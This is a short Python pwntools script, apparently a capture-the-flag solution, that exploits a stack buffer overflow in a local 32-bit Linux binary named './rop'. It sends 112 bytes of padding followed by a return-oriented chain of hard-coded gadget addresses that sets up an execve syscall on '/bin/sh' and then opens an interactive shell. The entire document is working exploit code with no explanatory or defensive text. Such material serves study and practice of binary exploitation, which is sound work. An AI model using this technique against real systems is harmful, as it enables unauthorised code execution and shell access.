
from pwn import *
context(arch='i386', os='linux')
context.log_level = 'debug'

pop_eax_ret         = 0x080bb196
pop_edx_ecx_ebx_ret = 0x0806eb90
int_0x80            = 0x08049421
binsh               = 0x080be408

p = process('./rop')
payload = flat([
    b'A' * 112,
    pop_eax_ret, 0xb,
    pop_edx_ecx_ebx_ret, 0, 0, binsh,
    int_0x80
])
p.sendline(payload)
p.interactive()


